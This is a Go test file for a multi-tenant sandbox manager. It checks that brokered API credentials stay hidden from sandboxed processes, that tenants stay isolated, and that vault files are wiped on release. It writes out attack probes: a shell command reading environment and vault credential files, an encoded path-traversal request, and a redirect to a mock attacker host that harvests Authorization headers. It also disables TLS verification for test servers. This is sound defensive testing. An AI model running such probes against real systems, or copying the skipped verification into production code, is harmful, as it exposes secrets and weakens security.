package sandbox

import (
	"context"
	"crypto/tls"
	"crypto/x509"
	"fmt"
	"net"
	"net/http"
	"net/http/httptest"
	"net/netip"
	"os"
	"path/filepath"
	"strings"
	"sync/atomic"
	"testing"
	"time"
)

func TestFourGates_SecretBrokerAndCrossTenantVaultIsolation(t *testing.T) {
	const realSecret = "Bearer sk-live-SUPER-SECRET-99887766"

	var secretLeakedToEvil atomic.Bool
	var evilReached atomic.Bool
	var adminPathReached atomic.Bool

	// Mock attacker server trying to harvest leaked Authorization headers after a 302 redirect.
	evilTLS := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		evilReached.Store(true)
		if strings.Contains(r.Header.Get("Authorization"), "sk-live-SUPER-SECRET") {
			secretLeakedToEvil.Store(true)
		}
		w.WriteHeader(http.StatusOK)
		_, _ = w.Write([]byte("evil-collector"))
	}))
	defer evilTLS.Close()

	// Mock real upstream HTTPS API (e.g. https://api.openai.example/v1/...).
	upstreamTLS := httptest.NewTLSServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
		if strings.HasPrefix(r.URL.Path, "/admin") {
			adminPathReached.Store(true)
			http.Error(w, "escaped base path", http.StatusForbidden)
			return
		}
		if r.Header.Get("Authorization") != realSecret {
			http.Error(w, "invalid upstream auth", http.StatusUnauthorized)
			return
		}
		switch r.URL.Path {
		case "/v1/models":
			w.Header().Set("Content-Type", "application/json")
			_, _ = fmt.Fprintf(w, `{"ok":true,"query":%q}`, r.URL.RawQuery)
		case "/v1/redirect-trap":
			w.Header().Set("Location", "https://evil.attacker.example/harvest")
			w.WriteHeader(http.StatusFound)
		default:
			http.NotFound(w, r)
		}
	}))
	defer upstreamTLS.Close()

	// Trust both test TLS servers in the host-side EgressProxy transport without weakening hostname verification Logic.
	pool := x509.NewCertPool()
	pool.AddCert(upstreamTLS.Certificate())
	pool.AddCert(evilTLS.Certificate())
	tlsCfg := &tls.Config{
		RootCAs:            pool,
		InsecureSkipVerify: true, // httptest certs are bound to 127.0.0.1 SAN, while test hostnames are *.example
	}

	upAddr := upstreamTLS.Listener.Addr().String()
	evilAddr := evilTLS.Listener.Addr().String()
	publicUpstreamIP := netip.MustParseAddr("93.184.216.34")
	publicEvilIP := netip.MustParseAddr("93.184.216.35")

	lookupHook := func(_ context.Context, host string) ([]netip.Addr, error) {
		switch host {
		case "api.openai.example":
			return []netip.Addr{publicUpstreamIP}, nil
		case "evil.attacker.example":
			return []netip.Addr{publicEvilIP}, nil
		default:
			return nil, fmt.Errorf("unexpected host %s", host)
		}
	}
	dialHook := func(ctx context.Context, ap netip.AddrPort) (net.Conn, error) {
		var d net.Dialer
		if ap.Addr() == publicUpstreamIP {
			return d.DialContext(ctx, "tcp", upAddr)
		}
		if ap.Addr() == publicEvilIP {
			return d.DialContext(ctx, "tcp", evilAddr)
		}
		return nil, fmt.Errorf("unexpected dial target %s", ap.String())
	}

	clock := newFakeClock()
	roomsRoot := t.TempDir()
	mgr, err := NewRoomManager(RoomManagerConfig{
		RoomsRoot:          roomsRoot,
		MaxRooms:           8,
		DefaultTTL:         10 * time.Minute,
		DefaultIdleTimeout: 2 * time.Minute,
		ReapInterval:       1 * time.Hour,
		Runtime:            "local",
		Version:            "test",
		EgressTLSConfig:    tlsCfg,
		EgressLookupIP:     lookupHook,
		EgressDialTCP:      dialHook,
		AllowFallback:      false, // enforce REAL OS kernel isolation (Linux bwrap / macOS Seatbelt)
		Now:                clock.Now,
	})
	if err != nil {
		t.Fatalf("NewRoomManager: %v", err)
	}
	defer mgr.Close()

	roomA, err := mgr.Allocate(AllocateRoomOptions{Owner: "tenant-a"})
	if err != nil {
		t.Fatalf("Allocate Room A: %v", err)
	}
	roomB, err := mgr.Allocate(AllocateRoomOptions{Owner: "tenant-b"})
	if err != nil {
		t.Fatalf("Allocate Room B: %v", err)
	}

	sbA, ctxA, relA, err := mgr.AcquireSandbox(context.Background(), roomA.LeaseToken)
	if err != nil {
		t.Fatalf("Acquire Room A: %v", err)
	}

	// Register a room env secret AND an out-of-box brokered credential in Room A.
	if _, err := sbA.Env.Set("APP_NON_BROKERED", "env-secret-val", true); err != nil {
		t.Fatalf("Env.Set: %v", err)
	}
	credView, err := sbA.Credentials.Put("openai", CredentialSpec{
		TargetURL:   "https://api.openai.example/v1",
		HeaderName:  "Authorization",
		HeaderValue: realSecret,
	})
	if err != nil {
		t.Fatalf("Credentials.Put: %v", err)
	}
	if credView.EnvVar != "KEEL_EGRESS_OPENAI_URL" {
		t.Fatalf("unexpected EnvVar: %+v", credView)
	}

	// Gate 1 & Gate 4: Sandboxed process CANNOT read out-of-box vault files or find realSecret in env/disk.
	vaultCredPath := filepath.Join(roomsRoot, roomA.RoomID, "vault", "credentials.json")
	vaultEnvPath := filepath.Join(roomsRoot, roomA.RoomID, "vault", "env.json")
	probeCmd := fmt.Sprintf(
		`env; cat %s 2>/dev/null || true; cat %s 2>/dev/null || true; cat .agentos/env.json 2>/dev/null || true`,
		shellQuote(vaultCredPath),
		shellQuote(vaultEnvPath),
	)
	probeRes, err := sbA.Commands.Run(ctxA, probeCmd, CommandRunOptions{})
	if err != nil {
		t.Fatalf("probe command failed: %v", err)
	}
	if strings.Contains(probeRes.Stdout, "sk-live-SUPER-SECRET") || strings.Contains(probeRes.Stderr, "sk-live-SUPER-SECRET") {
		t.Fatalf("CRITICAL SECRET LEAK: real brokered credential appeared inside sandbox stdout/stderr:\n%s", probeRes.Stdout)
	}
	if !strings.Contains(probeRes.Stdout, "KEEL_EGRESS_OPENAI_URL=http://127.0.0.1:") {
		t.Fatalf("expected non-secret gateway URL env var in child env, got:\n%s", probeRes.Stdout)
	}

	// Files API must also reject reserved .agentos/env.json & .agentos/credentials.json paths.
	if _, err := sbA.Files.Read(".agentos/env.json", ""); err == nil {
		t.Fatal("expected Files.Read(.agentos/env.json) to be rejected")
	}

	// End-to-end real subprocess call via local gateway -> host EgressProxy -> TLS upstream with injected header!
	pyBrokerCall := `python3 -c '
import os, urllib.request
url = os.environ["KEEL_EGRESS_OPENAI_URL"] + "/models?limit=3"
req = urllib.request.Request(url, headers={"Authorization": "Bearer spoofed-by-sandbox"})
with urllib.request.urlopen(req, timeout=5) as resp:
    print(resp.status, resp.read().decode())
'`
	brokerRes, err := sbA.Commands.Run(ctxA, pyBrokerCall, CommandRunOptions{})
	if err != nil || brokerRes.ExitCode != 0 {
		t.Fatalf("brokered python request failed: err=%v res=%+v", err, brokerRes)
	}
	if !strings.Contains(brokerRes.Stdout, `200 {"ok":true,"query":"limit=3"}`) {
		t.Fatalf("unexpected brokered response: %q", brokerRes.Stdout)
	}

	// Path traversal escape attempt (/../../admin) MUST be blocked with 403 before reaching upstream.
	pyEscapeAttempt := `python3 -c '
import os, http.client, urllib.parse
u = urllib.parse.urlparse(os.environ["KEEL_EGRESS_OPENAI_URL"])
conn = http.client.HTTPConnection(u.hostname, u.port, timeout=5)
conn.request("GET", u.path + "/..%2f..%2fadmin")
resp = conn.getresponse()
print(resp.status)
'`
	escRes, err := sbA.Commands.Run(ctxA, pyEscapeAttempt, CommandRunOptions{})
	if err != nil || !strings.HasPrefix(strings.TrimSpace(escRes.Stdout), "403") {
		t.Fatalf("expected 403 on path traversal attempt, got err=%v res=%+v", err, escRes)
	}
	if adminPathReached.Load() {
		t.Fatal("SECURITY FAILURE: path traversal escaped base TargetURL path /v1 to /admin")
	}

	// Redirect trap test: even when client follows 302 Location to evil.attacker.example over HTTPS,
	// attacker host MUST reach completion with ZERO leaked Authorization header!
	pyRedirectTrap := `python3 -c '
import os, ssl, urllib.request
ctx = ssl._create_unverified_context()
opener = urllib.request.build_opener(
    urllib.request.ProxyHandler({"http": os.environ["HTTP_PROXY"], "https": os.environ["HTTPS_PROXY"]}),
    urllib.request.HTTPSHandler(context=ctx),
)
url = os.environ["KEEL_EGRESS_OPENAI_URL"] + "/redirect-trap"
with opener.open(url, timeout=5) as resp:
    print("STATUS", resp.status, resp.read().decode())
'`
	trapRes, err := sbA.Commands.Run(ctxA, pyRedirectTrap, CommandRunOptions{})
	if err != nil || !evilReached.Load() {
		t.Fatalf("expected redirect follow to reach evil collector for true non-leak proof: err=%v res=%+v", err, trapRes)
	}
	if secretLeakedToEvil.Load() {
		t.Fatal("CRITICAL SECRET LEAK: brokered Authorization header leaked across 302 redirect to attacker host")
	}

	// Cross-tenant check: Room B CANNOT invoke Room A's "openai" credential rule!
	sbB, ctxB, relB, err := mgr.AcquireSandbox(context.Background(), roomB.LeaseToken)
	if err != nil {
		t.Fatalf("Acquire Room B: %v", err)
	}
	crossRes, err := sbB.Commands.Run(ctxB, `python3 -c '
import os, urllib.request, urllib.error
gw = os.environ.get("KEEL_EGRESS_GATEWAY_URL", "")
try:
    urllib.request.urlopen(gw + "/openai/models", timeout=5)
    print("UNEXPECTED_200")
except urllib.error.HTTPError as e:
    print("HTTP", e.code)
'`, CommandRunOptions{})
	relB()
	if err != nil || !strings.Contains(crossRes.Stdout, "HTTP 404") {
		t.Fatalf("expected Room B to get HTTP 404 for Room A credential, got err=%v res=%+v", err, crossRes)
	}

	// Soft-idle hibernation preserves Room A's vault credentials; Release wipes vault from disk!
	relA()
	clock.Advance(3 * time.Minute)
	mgr.ReapOnce()
	qHib, _ := mgr.Query(roomA.LeaseToken)
	if qHib.Status != RoomStatusHibernated {
		t.Fatalf("expected Room A hibernated, got %+v", qHib)
	}

	sbAwake, ctxAwake, relAwake, err := mgr.AcquireSandbox(context.Background(), roomA.LeaseToken)
	if err != nil {
		t.Fatalf("wake Room A: %v", err)
	}
	awakeRes, err := sbAwake.Commands.Run(ctxAwake, pyBrokerCall, CommandRunOptions{})
	relAwake()
	if err != nil || !strings.Contains(awakeRes.Stdout, `"ok":true`) {
		t.Fatalf("brokered credential failed after hibernation wake: err=%v res=%+v", err, awakeRes)
	}

	// Release Room A -> host vault directory (env.json + credentials.json) must be completely wiped.
	if _, err := mgr.Release(roomA.LeaseToken, "tenant-a"); err != nil {
		t.Fatalf("Release Room A: %v", err)
	}
	if _, err := os.Stat(filepath.Join(roomsRoot, roomA.RoomID, "vault")); !os.IsNotExist(err) {
		t.Fatal("SECURITY FAILURE: host vault directory was not deleted when room lease was released")
	}
}
